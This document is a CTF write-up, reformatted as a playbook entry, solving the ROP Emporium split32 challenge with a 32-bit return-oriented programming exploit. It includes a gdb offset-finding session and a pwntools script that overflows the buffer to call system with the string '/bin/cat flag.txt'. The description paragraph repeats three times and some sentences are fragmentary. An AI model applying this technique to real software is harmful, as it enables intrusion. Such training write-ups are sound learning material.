# Return Oriented Programming

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8A94D41E8CECCDD9`
> Repository: Hope0351/CTF-collection
> Original path: 01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-32bit-basic.md
> Source: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-32bit-basic.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** CTF Collection
**Difficulty:** 

## Description

Now, we know it has a buffer overflow vulnerability and it contains system function which makes things easier. Secondly, it has a string /bin/cat flag.txt. So, which means we can do:- Like, in 64bit we need to register to pass arguments, the 32bit calling convention differs, which means the function take parameters from stack. Due to this we have appended the useful string at the end of payload, which would be pushe dt stack and when system is called, it'll look for a string, hence executing the command.

## Concept

Now, we know it has a buffer overflow vulnerability and it contains system function which makes things easier. Secondly, it has a string /bin/cat flag.txt. So, which means we can do:- Like, in 64bit we need to register to pass arguments, the 32bit calling convention differs, which means the function take parameters from stack. Due to this we have appended the useful string at the end of payload, which would be pushe dt stack and when system is called, it'll look for a string, hence executing the command.

## Objective

Reproduce the documented solution for Return Oriented Programming and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Attacking Plan
- Finding offsets
- Payload
- Payload (command 2)

## Tools

python, pwntools, gdb, checksec, strings, file, radare2

## Phases

### exploitation: Attacking Plan

Now, we know it has a buffer overflow vulnerability and it contains system function which makes things easier. Secondly, it has a string /bin/cat flag.txt. So, which means we can do:- Like, in 64bit we need to register to pass arguments, the 32bit calling convention differs, which means the function take parameters from stack. Due to this we have appended the useful string at the end of payload, which would be pushe dt stack and when system is called, it'll look for a string, hence executing the

Documented artifact:
--------------------------------------------------------------
| buffer to EIP | system@plt | dummy_ret  | useful_string    |
--------------------------------------------------------------

### analysis: Finding offsets

Using gdb-'s extension plugin named gef we will create a cyclic buffer which will given as input, making it easier to get the offset.

**Expected:** gef➤  pattern create 100
[+] Generating a pattern of 100 bytes
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa
[+] Saved as '$_gef0'
gef➤  r
Starting program: /home/d4mianwayne/Pwning/fun/split32 
split by ROP Emporium
32bits

Contriving a reason to ask user for data...
> aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaa

Program received signal SIGSEGV, Segmentation fault.
[ Legend: Modified register | Code | Heap | Stack | String ]

-- snip --

[!] Cannot disassemble from $PC
[!] Cannot access memory at address 0x6161616c
──────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────────── threads ────
[#0] Id 1, Name: "split32", stopped 0x6161616c in ?? (), reason: SIGSEGV
──────────────────────────────────────────────────────────────────────────────

### analysis: Payload

The payload, as discussed earlier would be:- Then in python, it'll look like:- Let's craft the exploit:-

Documented artifact:
--------------------------------------------------------------
| buffer to EIP | system@plt | dummy_ret  | useful_string    |
--------------------------------------------------------------

### analysis: Payload (command 2)

The payload, as discussed earlier would be:- Then in python, it'll look like:- Let's craft the exploit:-

```python
payload = b"A"*44
payload += p32(0x08048430) # Address of `system`
payload += p32(0xdeadbeef) # dummy `ret`
payload += p32(0x804a030) # Address of `/bin/cat flag.txt`
```

### analysis: Pwning Time

Now, our exploit looks like:- Running the exploit:- Done!

```python
from pwn import *

p = process("./split32") # Starting process

payload = b"A"*44
payload += p32(0x08048430) # Address of `system`
payload += p32(0xdeadbeef) # dummy `ret`
payload += p32(0x804a030) # Address of `/bin/cat flag.txt`
p.sendlineafter(b"> ", payload) # Sending the payload after `> ` 
p.interactive() # Switch to interactive()
```

**Expected:** d4mianwayne@oracle:~/Pwning/fun$ python3 split32.py 
[+] Starting local process './split32': pid 5333
[*] Switching to interactive mode
<REDACTED_FLAG>
[*] Got EOF while reading in interactive
$ 
[*] Process './split32' stopped with exit code -11 (SIGSEGV) (pid 5333)
[*] Got EOF while sending in interactive
d4mianwayne@oracle:~/Pwning/fun$ cat flag.txt 
<REDACTED_FLAG>

## Source

- Repository: `Hope0351/CTF-collection`
- Path: `01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-32bit-basic.md`
- Commit: `e11efb67c3cc20678541ccef948f8fdc52ea764d`
- URL: https://github.com/Hope0351/CTF-collection/blob/e11efb67c3cc20678541ccef948f8fdc52ea764d/01-pwn/archives/PwnLand/BufferOverflows/ROP/rop-32bit-basic.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
